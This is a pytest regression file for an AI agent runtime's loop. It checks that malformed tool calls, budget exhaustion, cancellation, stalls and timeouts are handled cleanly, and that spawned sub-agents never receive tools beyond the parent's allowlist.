"""Loop regressions: rejected tool calls must not kill the run, a cancel
landing mid-sub-agent must propagate to the top level, and spawn tool-narrowing
must never widen into tools the parent didn't have. The real loop is driven
with a fake model (instance-level _model_turn) over a stub registry/trace —
no network, no LiteLLM."""
import asyncio
import json
import re
import tempfile
from pathlib import Path

import httpx
import pytest

from runtime.budget import Budget
from runtime.loop import AgentRuntime, _strip_think
from runtime.model_client import ContextWindowExceeded
from runtime.quick_reply import QuickReply, _display_name
from runtime.run_state import RunState
from runtime.selector import ToolSelector
from runtime.tool_base import ToolContext, ToolResult
from tools.agent.spawn import AgentSpawn

CFG = {
    "orchestrator": {"model": "local-orchestrator", "litellm_base": "http://x:4000"},
    "budgets": {"max_iterations": 8, "max_wall_clock_s": 60.0,
                "max_cost_usd": 1.0, "max_total_tokens": 100000},
    "privacy": {"remote_llm_tools": []},
}


class _StubTool:
    private = False

    def __init__(self, name):
        self.name = name

    def needs_confirmation(self, args, ctx):
        return False

    def to_openai_schema(self):
        return {"type": "function", "function": {"name": self.name, "description": "",
                                                 "parameters": {}}}


class _Registry:
    def __init__(self, names, real=None):
        self._tools = {n: _StubTool(n) for n in names}
        self._tools.update(real or {})

    def all(self):
        return list(self._tools.values())

    def get(self, name):
        return self._tools.get(name)

    def openai_schemas(self, allowed=None):
        return [t.to_openai_schema() for n, t in self._tools.items()
                if allowed is None or n in allowed]


class _Trace:
    def start_run(self, *a, **k): pass
    def log(self, *a, **k): pass
    def finish_run(self, *a, **k): pass


def _tc(name, arguments):
    """One assistant message carrying a single tool call."""
    return {"role": "assistant", "content": None,
            "tool_calls": [{"id": "c1", "type": "function",
                            "function": {"name": name, "arguments": arguments}}]}


def _final(text="done"):
    return {"role": "assistant", "content": text}


def _runtime(registry, script):
    """A drivable AgentRuntime: real loop, fake model. `script` is the list of
    assistant messages the fake _model_turn returns in order. Returns
    (runtime, seen) — seen collects the message lists each model turn got."""
    rt = AgentRuntime.__new__(AgentRuntime)
    rt.config = dict(CFG)
    rt.registry = registry
    rt.selector = ToolSelector(registry, rt.config)
    rt.trace = _Trace()
    rt.system_prompt = "test"
    rt.skill_catalog = ""
    rt.litellm_base = "http://x:4000"
    rt.model = "local-orchestrator"
    rt.cost_table = {}
    rt.brain_info = {}
    rt.vision_enabled = False
    rt._local_concurrency = {}
    rt._local_aliases = frozenset()
    rt._model_sems = {}
    rt._poll_safe = set()
    turns = list(script)
    seen = []

    async def fake_turn(messages, tools_schema, model=None, think=True, sampling=None):
        seen.append(messages)
        return {"message": turns.pop(0), "usage": {}}
    rt._model_turn = fake_turn
    return rt, seen


def _spawn_rt(script, child_run):
    """A runtime whose agent.spawn child runs are faked: depth-0 runs the real
    loop, anything deeper calls `child_run(task, **kwargs)` instead."""
    rt, seen = _runtime(
        _Registry(["agent.spawn", "fs.read", "fs.write"],
                  real={"agent.spawn": AgentSpawn()}), script)
    real_run = rt.run

    async def run_proxy(msg, **kw):
        if kw.get("depth", 0) > 0:
            return await child_run(msg, **kw)
        return await real_run(msg, **kw)
    rt.run = run_proxy
    return rt, seen


# ---- rejected tool calls: args stay None; the trajectory must not crash ----

def test_invalid_json_args_keeps_run_alive():
    rt, _ = _runtime(_Registry(["fs.read"]), [_tc("fs.read", "{not json"), _final("recovered")])
    out = asyncio.run(rt.run("do a thing"))
    assert out["status"] == "ok" and out["answer"] == "recovered"
    assert "invalid JSON args" in out["trajectory"]


def test_malformed_tool_call_entry_keeps_run_alive():
    # No "function" payload and no "id" at all — must degrade to an error
    # tool-result fed back to the model, not an [Internal error] run death.
    bad = {"role": "assistant", "content": None, "tool_calls": [{"type": "function"}]}
    rt, _ = _runtime(_Registry(["fs.read"]), [bad, _final("recovered")])
    out = asyncio.run(rt.run("do a thing"))
    assert out["status"] == "ok" and out["answer"] == "recovered"
    assert "malformed tool call" in out["trajectory"]


def test_non_dict_tool_args_keep_run_alive():
    # Valid JSON, but a list — tool args must be an object; error result, no crash.
    rt, _ = _runtime(_Registry(["fs.read"]), [_tc("fs.read", "[1, 2]"), _final("recovered")])
    out = asyncio.run(rt.run("do a thing"))
    assert out["status"] == "ok" and out["answer"] == "recovered"
    assert "must be a JSON object" in out["trajectory"]


# ---- spawn budget exhaustion: an enabled-but-spent ceiling refuses the spawn ----

def test_spawn_refused_when_parent_token_ceiling_spent():
    calls = []

    async def child(msg, **kw):
        calls.append(kw)
        return {"status": "ok", "answer": "x", "run_id": "s", "budget": {}}
    rt, _ = _spawn_rt([_tc("agent.spawn", json.dumps({"task": "t"})),
                       _final("wrapped up")], child)
    # Token ceiling ENABLED but tiny; the first model turn's reported usage
    # spends it, so the same-turn spawn computes a remaining allowance of 0.
    rt.config = dict(CFG, budgets={"max_iterations": 8, "max_wall_clock_s": 60.0,
                                   "max_cost_usd": 0.0, "max_total_tokens": 10})
    base_turn = rt._model_turn

    async def usage_turn(messages, tools_schema, model=None, think=True, sampling=None):
        out = await base_turn(messages, tools_schema, model=model, think=think,
                              sampling=sampling)
        out["usage"] = {"prompt_tokens": 5000, "completion_tokens": 10}
        return out
    rt._model_turn = usage_turn
    out = asyncio.run(rt.run("delegate"))
    assert calls == []                                  # the child never ran
    assert "token budget is exhausted" in out["trajectory"]
    # The parent's own (enabled) ceiling then trips on the next tick.
    assert out["status"] == "budget_exceeded"


def test_spawn_with_disabled_parent_dims_inherits_unlimited():
    captured = {}

    async def child(msg, **kw):
        captured.update(kw)
        return {"status": "ok", "answer": "x", "run_id": "s",
                "budget": {"cost_usd": 0.0, "tokens": {}}}
    rt, _ = _spawn_rt([_tc("agent.spawn", json.dumps({"task": "t"})), _final()], child)
    # 0 ceilings = DISABLED (Budget.check reads 0 as "no ceiling"): the child
    # legitimately inherits "unlimited" rather than being refused.
    rt.config = dict(CFG, budgets={"max_iterations": 8, "max_wall_clock_s": 0.0,
                                   "max_cost_usd": 0.0, "max_total_tokens": 0})
    out = asyncio.run(rt.run("delegate"))
    assert out["status"] == "ok"
    assert captured["budget_overrides"]["max_cost_usd"] == 0.0
    assert captured["budget_overrides"]["max_total_tokens"] == 0
    assert captured["budget_overrides"]["max_wall_clock_s"] == 0.0


def test_spawn_refused_when_parent_wall_ceiling_spent():
    """Enabled wall clock, fully spent: refuse the spawn like cost/tokens do.
    The old max(1.0, …) floor handed the child a ONE-SECOND ceiling that killed
    it on its second tick (eval gaia-cca530fc 2026-10-08: the stall hard-stop's
    auto-delegate died at 5.6s with limit 1.0 after a 125s model swap)."""
    calls = []

    async def child(msg, **kw):
        calls.append(kw)
        return {"status": "ok", "answer": "x", "run_id": "s", "budget": {}}
    rt, _ = _spawn_rt([_tc("agent.spawn", json.dumps({"task": "t"})),
                       _final("wrapped up")], child)
    # Wall ceiling ENABLED but tiny; the first model turn's sleep spends it, so
    # the same-turn spawn computes a remaining allowance of <= 0.
    rt.config = dict(CFG, budgets={"max_iterations": 8, "max_wall_clock_s": 0.2,
                                   "max_cost_usd": 0.0, "max_total_tokens": 0})
    base_turn = rt._model_turn

    async def slow_turn(messages, tools_schema, model=None, think=True, sampling=None):
        await asyncio.sleep(0.3)
        return await base_turn(messages, tools_schema, model=model, think=think,
                               sampling=sampling)
    rt._model_turn = slow_turn
    out = asyncio.run(rt.run("delegate"))
    assert calls == []                                  # the child never ran
    assert "wall-clock budget is exhausted" in out["trajectory"]
    # The parent's own (enabled) ceiling then trips on the next tick.
    assert out["status"] == "budget_exceeded"


# ---- cancellation: a cancel that lands mid-child must cancel the whole run ----

def test_cancel_during_child_propagates_to_top_level():
    async def child(msg, **kw):
        # Simulate the web /cancel arriving mid-child: the child run's own
        # handler swallows the CancelledError and returns a "cancelled" dict.
        asyncio.current_task().cancel()
        try:
            await asyncio.sleep(0)
        except asyncio.CancelledError:
            return {"status": "cancelled", "answer": "", "run_id": "sub",
                    "budget": {"cost_usd": 0.25, "tokens": {"prompt": 10}}}
        raise AssertionError("cancel did not arrive")
    rt, _ = _spawn_rt([_tc("agent.spawn", json.dumps({"task": "subtask"})),
                       _final("parent continued — wrong")], child)
    out = asyncio.run(rt.run("delegate this"))
    assert out["status"] == "cancelled"
    # Budget reconciliation still ran before the cancellation propagated.
    assert out["budget"]["cost_usd"] == 0.25
    assert out["budget"]["tokens"]["prompt"] == 10


def test_top_level_cancel_still_clean():
    async def fake_turn(messages, tools_schema, model=None, think=True, sampling=None):
        asyncio.current_task().cancel()
        await asyncio.sleep(0)   # CancelledError raised here
    rt, _ = _runtime(_Registry([]), [])
    rt._model_turn = fake_turn
    out = asyncio.run(rt.run("hello"))
    assert out["status"] == "cancelled" and "cancelled" in out["error"]


def test_normal_child_completion_unaffected():
    seen_kw = {}

    async def child(msg, **kw):
        seen_kw.update(kw)
        return {"status": "ok", "answer": "child answer", "run_id": "sub",
                "budget": {"cost_usd": 0.10, "tokens": {"completion": 5}}}
    rt, _ = _spawn_rt([_tc("agent.spawn", json.dumps({"task": "subtask"})),
                       _final("parent done")], child)
    out = asyncio.run(rt.run("delegate this"))
    assert out["status"] == "ok" and out["answer"] == "parent done"
    assert seen_kw["depth"] == 1


def test_spawn_inherits_store_and_sandbox_overrides(tmp_path):
    """Children stay inside the parent's eval stores and container config."""
    captured = {}

    async def child(msg, **kw):
        captured.update(kw)
        return {"status": "ok", "answer": "x", "run_id": "s", "budget": {}}

    rt, _ = _spawn_rt([_tc("agent.spawn", json.dumps({"task": "t"})),
                       _final()], child)
    overrides = {
        "tools_patch": {
            "memory": {"db_path": str(tmp_path / "memory.db")},
            "rag": {"db_path": str(tmp_path / "rag.db")},
            "code": {"container": {"id": "eval-container"}},
        },
        "config_patch": {"web": {"projects_dir": str(tmp_path / "projects")}},
    }
    out = asyncio.run(rt.run("delegate", run_overrides=overrides))
    assert out["status"] == "ok"
    child_overrides = captured["run_overrides"]
    assert child_overrides["tools_patch"] == overrides["tools_patch"]
    assert child_overrides["config_patch"] == overrides["config_patch"]
    assert captured["tool_expansion"] is False


# ---- spawn tool-narrowing: a child never gets tools the parent didn't have ----

def test_spawn_rejects_request_outside_parent_tools():
    calls = []

    async def child(msg, **kw):
        calls.append(kw)
        return {"status": "ok", "answer": "x", "run_id": "s", "budget": {}}
    rt, seen = _spawn_rt(
        [_tc("agent.spawn", json.dumps({"task": "t", "tools": ["fs.write"]})),
         _final("reported")], child)
    out = asyncio.run(rt.run("delegate", tools=["agent.spawn", "fs.read"]))
    assert out["status"] == "ok"
    assert calls == []                                   # the child never ran
    tool_msg = json.loads([m for m in seen[-1] if m.get("role") == "tool"][-1]["content"])
    assert tool_msg["status"] == "error" and "none of the requested tools" in tool_msg["error"]
    # The error names what IS permitted, so the model can retry sensibly.
    assert "agent.spawn" in tool_msg["error"] and "fs.read" in tool_msg["error"]


def test_spawn_allows_explicit_empty_tools_list():
    """Explicit tools=[] requests a tool-free reasoning/map worker (e.g. swarm)
    rather than failing as an empty allowlist intersection."""
    captured = {}

    async def child(msg, **kw):
        captured.update(kw)
        return {"status": "ok", "answer": "pure", "run_id": "s", "budget": {}}
    rt, _ = _spawn_rt(
        [_tc("agent.spawn", json.dumps({"task": "t", "tools": []})),
         _final("done")], child)
    out = asyncio.run(rt.run("delegate", tools=["agent.spawn", "fs.read"]))
    assert out["status"] == "ok"
    assert captured["tools"] == []


def test_spawn_no_request_inherits_parent_tools_and_disabled():
    captured = {}

    async def child(msg, **kw):
        captured.update(kw)
        return {"status": "ok", "answer": "x", "run_id": "s", "budget": {}}
    rt, _ = _spawn_rt([_tc("agent.spawn", json.dumps({"task": "t"})), _final()], child)
    out = asyncio.run(rt.run("delegate", tools=["agent.spawn", "fs.read"],
                             disabled_tools={"fs.write"}))
    assert out["status"] == "ok"
    assert captured["tools"] == ["agent.spawn", "fs.read"]   # exactly the parent's set
    assert captured["disabled_tools"] == {"fs.write"}        # propagated into the child


def test_brain_gate_child_still_gets_code_run():
    """The brain gate narrows the BRAIN's direct toolset, not the run's
    privileges: a spawned child that asks for code.run must get it even
    though the gated parent's allowlist lacks it (live demo v3: the
    specialist child could write fib.py but had no tool to run it)."""
    captured = {}

    async def child(msg, **kw):
        captured.update(kw)
        return {"status": "ok", "answer": "x", "run_id": "s", "budget": {}}
    rt, _ = _spawn_rt(
        [_tc("agent.spawn", json.dumps({"task": "t",
                                        "tools": ["code.run", "fs.write"]})),
         _final()], child)
    rt.config["tools"] = {"code": {"brain_mode": "verify"}}
    rt.config["models"] = {"slots": {"specialist": "sp"},
                           "presets": {"sp": {"strengths": ["coding"],
                                              "alias": "local-specialist"}}}
    out = asyncio.run(rt.run("delegate", tools=["agent.spawn", "fs.write"]))
    assert out["status"] == "ok"
    assert captured["tools"] == ["code.run", "fs.write"]


def test_spawn_partial_intersection_narrows_quietly():
    captured = {}

    async def child(msg, **kw):
        captured.update(kw)
        return {"status": "ok", "answer": "x", "run_id": "s", "budget": {}}
    rt, _ = _spawn_rt(
        [_tc("agent.spawn", json.dumps({"task": "t", "tools": ["fs.read", "fs.write"]})),
         _final()], child)
    out = asyncio.run(rt.run("delegate", tools=["agent.spawn", "fs.read"]))
    assert out["status"] == "ok"
    assert captured["tools"] == ["fs.read"]   # fs.write dropped, not granted


# ---- selector: an explicit list (even empty) is not "no preference" ----

def _sel(names, cfg=None):
    return ToolSelector(_Registry(names), cfg or {})


def test_select_explicit_empty_list_means_no_tools():
    assert _sel(["fs.read"]).select("anything", requested=[]) == []


def test_select_explicit_list_matching_nothing_is_not_all():
    assert _sel(["fs.read"]).select("anything", requested=["bogus.tool"]) == []


def test_select_none_keeps_all_mode_behavior():
    assert _sel(["fs.read"], {"tool_selection": {"mode": "all"}}).select("hi") is None


def test_select_none_keeps_auto_mode_behavior():
    s = _sel(["fs.read", "web.search"],
             {"tool_selection": {"mode": "auto",
                                 "keyword_namespaces": {"web": ["search"]}}})
    assert s.select("please search the web") == ["web.search"]


def test_select_preset_all_override_keeps_explicit_allowlist_precedence():
    s = _sel(["fs.read", "web.search"],
             {"tool_selection": {"mode": "auto",
                                 "keyword_namespaces": {"web": ["search"]}}})
    assert s.select("please search the web", mode="all") is None
    assert s.select("please search the web", requested=["fs.read"],
                    mode="all") == ["fs.read"]


def test_select_preset_all_override_respects_disabled():
    s = _sel(["fs.read", "web.search"], {"tool_selection": {"mode": "auto"}})
    assert s.select("hi", disabled={"web.search"}, mode="all") == ["fs.read"]


def test_loop_uses_active_preset_tool_selection_override():
    reg = _Registry(["fs.read", "web.search"])
    rt, _ = _runtime(reg, [_final("ok")])
    rt.config["tool_selection"] = {
        "mode": "auto", "keyword_namespaces": {"web": ["search"]},
    }
    rt.config["models"] = {"presets": {"ripple": {
        "alias": "local-orchestrator", "profile": {"tool_selection": "all"},
    }}}
    rt.selector = ToolSelector(reg, rt.config)
    events = []

    async def on_event(event):
        events.append(event)

    asyncio.run(rt.run("please search", on_event=on_event))
    selected = next(e for e in events if e["type"] == "tool_selection")
    assert selected["data"]["selected"] == "all"
    assert set(selected["data"]["available"]) == {"fs.read", "web.search"}


def test_select_auto_empty_still_falls_back_to_all():
    # Auto selecting nothing (trivial message, no core/keyword match) still
    # degrades to 'all' — only EXPLICIT lists stopped falling back.
    s = _sel(["fs.read"], {"tool_selection": {"mode": "auto"}})
    assert s.select("hi") is None


def test_select_explicit_still_respects_disabled():
    s = _sel(["fs.read", "fs.write"])
    assert s.select("x", requested=["fs"], disabled={"fs.write"}) == ["fs.read"]


# ---- loop: run_overrides["force_tools"] joins the frozen selection ----
# Plugin-declared project tools (web layer fires the project_tools hook) must
# be reachable even when no keyword selects their namespace — same shape as
# the /goal force-add, but honoring the admin's disabled list.

_FORCE_CFG = {"mode": "auto", "core_namespaces": ["llm"],
              "keyword_namespaces": {}}


def _force_run(force, disabled=()):
    reg = _Registry(["web.search", "llm.call", "graph.build", "graph.query"])
    rt, _ = _runtime(reg, [_final("ok")])
    # ToolSelector snapshots its config at construction — set THEN rebuild.
    rt.config["tool_selection"] = dict(_FORCE_CFG)
    rt.selector = ToolSelector(reg, rt.config)
    events = []

    async def on_event(ev):
        events.append(ev)

    asyncio.run(rt.run("how does auth connect to the db?",
                       run_overrides={"force_tools": force},
                       disabled_tools=set(disabled),
                       on_event=on_event))
    sel = next(e for e in events if e["type"] == "tool_selection")
    return sel["data"]["selected"]


def test_force_tools_appended_and_unknown_dropped():
    selected = _force_run(["graph.build", "graph.query", "graph.bogus"])
    assert "graph.build" in selected
    assert "graph.query" in selected
    assert "graph.bogus" not in selected


def test_force_tools_admin_default_disabled_set_does_not_crash():
    reg = _Registry(["web.search", "llm.call", "graph.build"])
    rt, _ = _runtime(reg, [_final("ok")])
    rt.config["tool_selection"] = dict(_FORCE_CFG)
    rt.selector = ToolSelector(reg, rt.config)
    events = []

    async def on_event(ev):
        events.append(ev)

    out = asyncio.run(rt.run("how does auth connect to the db?",
                             run_overrides={"force_tools": ["graph.build"]},
                             is_admin=True, on_event=on_event))
    assert out["status"] == "ok"
    sel = next(e for e in events if e["type"] == "tool_selection")
    assert "graph.build" in sel["data"]["selected"]


def test_force_tools_uses_run_local_admin_patterns():
    reg = _Registry(["web.search", "llm.call", "graph.build"])
    rt, _ = _runtime(reg, [_final("ok")])
    rt.config["tool_selection"] = dict(_FORCE_CFG)
    rt.selector = ToolSelector(reg, rt.config)
    events = []

    async def on_event(ev):
        events.append(ev)

    out = asyncio.run(rt.run(
        "how does auth connect to the db?",
        run_overrides={"force_tools": ["graph.build"],
                       "config_patch": {"security": {
                           "admin_only_tools": ["graph.build"]}}},
        on_event=on_event))
    assert out["status"] == "ok"
    sel = next(e for e in events if e["type"] == "tool_selection")
    assert "graph.build" not in sel["data"]["selected"]


def test_force_tools_respects_disabled():
    selected = _force_run(["graph.build", "graph.query"],
                          disabled={"graph.build"})
    assert "graph.build" not in selected
    assert "graph.query" in selected


def test_force_tools_noop_when_selector_returns_all():
    # mode 'all' (select() -> None) already exposes everything — the list
    # must not crash the run or change the 'all' verdict.
    reg = _Registry(["web.search", "graph.build"])
    rt, _ = _runtime(reg, [_final("ok")])
    events = []

    async def on_event(ev):
        events.append(ev)

    asyncio.run(rt.run("hi", run_overrides={"force_tools": ["graph.build"]},
                       on_event=on_event))
    sel = next(e for e in events if e["type"] == "tool_selection")
    assert sel["data"]["selected"] == "all"
    assert set(sel["data"]["available"]) == {"web.search", "graph.build"}


# ---- selector: full_toolset_keywords expose everything (selftest) ----

def test_select_full_toolset_keyword_returns_all():
    names = ["fs.read", "fs.write", "web.search", "rag.index"]
    s = _sel(names, {"tool_selection": {"mode": "auto",
                                        "core_namespaces": ["fs.read"],
                                        "full_toolset_keywords": ["selftest"]}})
    assert s.select("run a selftest of the tools") == names


def test_select_full_toolset_keyword_respects_disabled():
    s = _sel(["fs.read", "fs.write"],
             {"tool_selection": {"mode": "auto",
                                 "full_toolset_keywords": ["selftest"]}})
    assert s.select("selftest please", disabled={"fs.write"}) == ["fs.read"]


def test_select_full_toolset_keyword_loses_to_explicit_list():
    s = _sel(["fs.read", "fs.write"],
             {"tool_selection": {"mode": "auto",
                                 "full_toolset_keywords": ["selftest"]}})
    assert s.select("selftest", requested=["fs.read"]) == ["fs.read"]


def test_select_full_toolset_keyword_not_in_all_mode():
    # 'all' mode already returns everything; the keyword must not break it.
    s = _sel(["fs.read"], {"tool_selection": {"mode": "all",
                                              "full_toolset_keywords": ["selftest"]}})
    assert s.select("selftest") is None


def test_routing_nudge_uses_run_local_config():
    rt, _ = _runtime(_Registry([]), [_final("done")])
    events = []

    async def on_event(ev):
        events.append(ev)

    out = asyncio.run(rt.run(
        "implement a parser and fix this code",
        run_overrides={"config_patch": {"tool_selection": {
            "routing_nudge": {"enabled": False}}}},
        on_event=on_event))
    assert out["status"] == "ok"
    assert not [e for e in events if e["type"] == "route_decision"]


# ---- selector: category aliases (the gate-prompt / tools.load vocabulary) ----

_NAMES = ["code.execute", "code.patch", "lint.run", "test.run", "architect",
          "fs.read", "fs.write", "archives.create", "pdf.create",
          "verify.score", "trace.query", "chain.run", "mcp.call",
          "web.search", "git.status"]


def test_expand_category_alias_coding():
    s = _sel(_NAMES)
    assert s.select("x", requested=["coding"]) == [
        "code.execute", "code.patch", "lint.run", "test.run", "architect"]


def test_expand_category_alias_verification():
    s = _sel(_NAMES)
    assert s.select("x", requested=["verification"]) == ["verify.score", "trace.query"]


def test_expand_category_alias_integration():
    s = _sel(_NAMES)
    assert s.select("x", requested=["integration"]) == ["chain.run", "mcp.call"]


def test_expand_alias_mixed_with_exact_names_and_namespaces():
    s = _sel(_NAMES)
    assert s.select("x", requested=["files", "git", "web.search"]) == [
        "fs.read", "fs.write", "archives.create", "pdf.create",
        "web.search", "git.status"]


def test_expand_unknown_category_still_resolves_nothing():
    s = _sel(_NAMES)
    assert s.select("x", requested=["bogus-category"]) == []


# ---- stall watchdog + turn timeout: a hung turn ends the run as "stalled" ----

class _SilentStream:
    """A streaming response that never emits a line (zombie backend)."""
    status_code = 200

    async def __aenter__(self): return self
    async def __aexit__(self, *exc): return False

    async def aiter_lines(self):
        await asyncio.sleep(3600)       # silence, forever
        yield ""                        # pragma: no cover — never reached


class _SilentClient:
    def __init__(self, timeout=None): pass
    async def __aenter__(self): return self
    async def __aexit__(self, *exc): return False
    def stream(self, *a, **k): return _SilentStream()


class _DripStream:
    """Emits a content chunk every 10ms forever — alive, but never finishes."""
    status_code = 200

    async def __aenter__(self): return self
    async def __aexit__(self, *exc): return False

    async def aiter_lines(self):
        while True:
            await asyncio.sleep(0.01)
            yield 'data: {"choices":[{"delta":{"content":"x"}}]}'


class _DripClient:
    def __init__(self, timeout=None): pass
    async def __aenter__(self): return self
    async def __aexit__(self, *exc): return False
    def stream(self, *a, **k): return _DripStream()


class _SeqStream:
    """Plays back a fixed list of SSE lines, then ends the stream."""
    def __init__(self, lines):
        self._lines = lines
        self.status_code = 200

    async def __aenter__(self): return self
    async def __aexit__(self, *exc): return False

    async def aiter_lines(self):
        for line in self._lines:
            yield line


class _SeqClient:
    scripts: list = []

    def __init__(self, timeout=None): pass
    async def __aenter__(self): return self
    async def __aexit__(self, *exc): return False
    def stream(self, *a, **k): return _SeqStream(_SeqClient.scripts.pop(0))


class _TimeoutClient:
    """Every POST times out (httpx-side), as when a non-streaming turn overruns."""
    def __init__(self, timeout=None): pass
    async def __aenter__(self): return self
    async def __aexit__(self, *exc): return False

    async def post(self, *a, **k):
        raise httpx.TimeoutException("read timed out")


def _cfg(rt, **budget_over):
    """Swap in a fresh config (the shared CFG dicts must never be mutated)."""
    orch = dict(CFG["orchestrator"])
    budgets = dict(CFG["budgets"])
    orch.update(budget_over.pop("orchestrator", {}))
    budgets.update(budget_over.pop("budgets", {}))
    rt.config = {**CFG, "orchestrator": orch, "budgets": budgets}
    return rt


def test_silent_stream_trips_stall_watchdog_run_ends_stalled(monkeypatch):
    monkeypatch.setenv("LITELLM_MASTER_KEY", "k")
    monkeypatch.setattr("runtime.model_client.httpx.AsyncClient", _SilentClient)
    rt, _ = _runtime(_Registry([]), [])
    _cfg(rt, budgets={"stall_s": 0.05})
    out = asyncio.run(rt.run("hi", stream=True))
    assert out["status"] == "stalled"
    assert "no streamed output" in out["error"]        # silence, not a timeout
    assert "[Run terminated: model stalled]" in out["answer"]
    assert "Partial result" in out["answer"]


def test_streaming_total_turn_timeout_ends_run_stalled(monkeypatch):
    monkeypatch.setenv("LITELLM_MASTER_KEY", "k")
    monkeypatch.setattr("runtime.model_client.httpx.AsyncClient", _DripClient)
    rt, _ = _runtime(_Registry([]), [])
    _cfg(rt, orchestrator={"turn_timeout_s": 0.05}, budgets={"stall_s": 60})
    out = asyncio.run(rt.run("hi", stream=True))
    assert out["status"] == "stalled"
    assert "total turn timeout" in out["error"]        # timeout, not silence


def test_turn_timeout_ends_run_stalled_not_internal_error(monkeypatch):
    monkeypatch.setenv("LITELLM_MASTER_KEY", "k")
    monkeypatch.setattr("runtime.model_client.httpx.AsyncClient", _TimeoutClient)
    rt, _ = _runtime(_Registry([]), [])
    del rt._model_turn                                 # use the REAL non-streaming turn
    _cfg(rt, orchestrator={"turn_timeout_s": 7})
    out = asyncio.run(rt.run("hi"))                    # stream=False path
    assert out["status"] == "stalled"
    assert "total turn timeout" in out["error"]
    assert "Internal error" not in out["answer"]


def test_stall_watchdog_never_fires_during_tool_execution(monkeypatch):
    monkeypatch.setenv("LITELLM_MASTER_KEY", "k")
    monkeypatch.setattr("runtime.model_client.httpx.AsyncClient", _SeqClient)
    _SeqClient.scripts = [
        ['data: {"choices":[{"delta":{"tool_calls":[{"index":0,"id":"c1",'
        '"function":{"name":"slow.tool","arguments":"{}"}}]}}]}',
         "data: [DONE]"],
        ['data: {"choices":[{"delta":{"content":"survived"}}]}',
         "data: [DONE]"],
    ]

    class _SlowTool(_StubTool):
        async def execute(self, args, ctx):
            await asyncio.sleep(0.2)                   # silent stretch >> stall_s
            return ToolResult(status="ok", result="done")

    rt, _ = _runtime(_Registry([], real={"slow.tool": _SlowTool("slow.tool")}), [])
    _cfg(rt, budgets={"stall_s": 0.05})
    out = asyncio.run(rt.run("run the slow tool", stream=True))
    assert out["status"] == "ok" and out["answer"] == "survived"


def test_turn_timeout_plumbed_to_both_turn_paths(monkeypatch):
    seen = []

    class _RecStream:
        status_code = 200
        async def __aenter__(self): return self
        async def __aexit__(self, *exc): return False
        async def aiter_lines(self):
            yield "data: [DONE]"

    class _RecClient:
        def __init__(self, *a, **k): pass   # shared client: built once, no timeout
        async def __aenter__(self): return self
        async def __aexit__(self, *exc): return False

        async def post(self, *a, **k):
            seen.append(k.get("timeout"))   # per-request timeout
            class R:
                status_code = 200
                def json(self):
                    return {"choices": [{"message": {"role": "assistant", "content": "ok"}}],
                            "usage": {}}
            return R()

        def stream(self, *a, **k):
            seen.append(k.get("timeout"))   # per-request timeout
            return _RecStream()

    monkeypatch.setenv("LITELLM_MASTER_KEY", "k")
    monkeypatch.setattr("runtime.model_client.httpx.AsyncClient", _RecClient)
    rt, _ = _runtime(_Registry([]), [])
    del rt._model_turn                                 # real non-streaming turn
    _cfg(rt, orchestrator={"turn_timeout_s": 321})
    asyncio.run(rt._model_turn([], []))
    asyncio.run(rt._model_turn_streaming([], [], None))
    assert [(t.connect, t.read) for t in seen] == [(10.0, 321.0), (10.0, 321.0)]


def test_turn_timeout_and_stall_defaults():
    rt, _ = _runtime(_Registry([]), [])
    assert rt._turn_timeout_s() == 900.0
    assert rt._stall_s() == 180.0


# ---- wall-clock 0 = no ceiling (local-first budget posture) ----

def test_run_completes_with_wall_clock_disabled():
    rt, _ = _runtime(_Registry([]), [_final("all good")])
    _cfg(rt, budgets={"max_wall_clock_s": 0})
    out = asyncio.run(rt.run("hello"))
    assert out["status"] == "ok" and out["answer"] == "all good"


# ---- small fixes ----

def test_strip_think_unterminated_block_removed():
    assert _strip_think("answer<think>unfinished chain") == "answer"
    assert _strip_think("<think>only chain") == ""
    assert _strip_think("a<think>x</think>b") == "ab"               # closed pair
    assert _strip_think("a<think>x</think>b<think>tail") == "ab"    # mixed
    assert _strip_think("plain") == "plain"


def test_strip_think_gemma4_channel_markup_removed():
    # Gemma4 wraps thought in channel frames; llama.cpp's PEG parser fails on
    # EMPTY thought frames (trivial replies) and falls back to raw text — the
    # markup must never reach the answer (live: gemma-4-19b brain, 2026-09).
    empty = "<|channel>thought\n<channel|><channel|>BRAIN-SWAP-OK"
    assert _strip_think(empty) == "BRAIN-SWAP-OK"
    thought = "<|channel>thought\n<channel|>deep thoughts<channel|>the answer"
    assert _strip_think(thought) == "the answer"
    # truncated turn mid-thought -> strip to end, like an unterminated <think>
    assert _strip_think("ok<|channel>thought\n<channel|>unfinished") == "ok"
    # plain text and qwen-style <think> unaffected
    assert _strip_think("plain") == "plain"
    assert _strip_think("a<think>x</think>b") == "ab"


def test_tmp_dir_cleaned_when_setup_raises(monkeypatch):
    # An exception between tmp-dir creation and the loop's main try (here: the
    # tool selector blowing up) must not leak the per-run scratch dir. Invoke
    # the finalizer explicitly: GC timing under xdist is not a reliable oracle.
    import runtime.loop as loop_mod
    created = []
    real_setup = loop_mod._setup_scratch

    def capture_setup(*args):
        path, tmp_obj = real_setup(*args)
        created.append(tmp_obj)
        return path, tmp_obj

    monkeypatch.setattr(loop_mod, "_setup_scratch", capture_setup)
    rt, _ = _runtime(_Registry([]), [])

    class _BoomSelector:
        mode = "all"
        def select(self, *a, **k):
            raise RuntimeError("boom in setup")
    rt.selector = _BoomSelector()
    rid = "deadbeef-cleanup-test"
    tmp = Path(tempfile.gettempdir())
    before = set(tmp.glob(f"orchrun-{rid[:8]}-*"))
    try:
        asyncio.run(rt.run("hi", run_id=rid))
    except RuntimeError:
        pass
    assert len(created) == 1 and created[0] is not None
    created[0].cleanup()
    leaked = [p for p in tmp.glob(f"orchrun-{rid[:8]}-*") if p not in before]
    assert leaked == []


def test_truncated_tool_result_is_valid_json():
    big = ToolResult(status="ok", result={"blob": "x" * 50000})
    msg = big.to_model_message()
    parsed = json.loads(msg)                           # the old splice didn't parse
    assert parsed["status"] == "ok" and parsed["__truncated__"] is True
    assert len(msg) < 21000


def test_select_all_mode_applies_disabled():
    # 'all' + disabled must materialize the filtered list — None would mean
    # "every tool" downstream and silently expose the disabled ones.
    s = _sel(["fs.read", "fs.write"], {"tool_selection": {"mode": "all"}})
    assert s.select("hi", disabled={"fs.write"}) == ["fs.read"]


def test_select_static_mode_without_list_applies_disabled():
    s = _sel(["fs.read", "fs.write"], {"tool_selection": {"mode": "static"}})
    assert s.select("hi", disabled={"fs.write"}) == ["fs.read"]
    # ... while no disabled set keeps the old "None = all" behaviour.
    assert _sel(["fs.read"], {"tool_selection": {"mode": "static"}}).select("hi") is None


def test_display_name_whitespace_only_handle_no_crash():
    assert _display_name("___") == "___"               # raw fallback, no IndexError
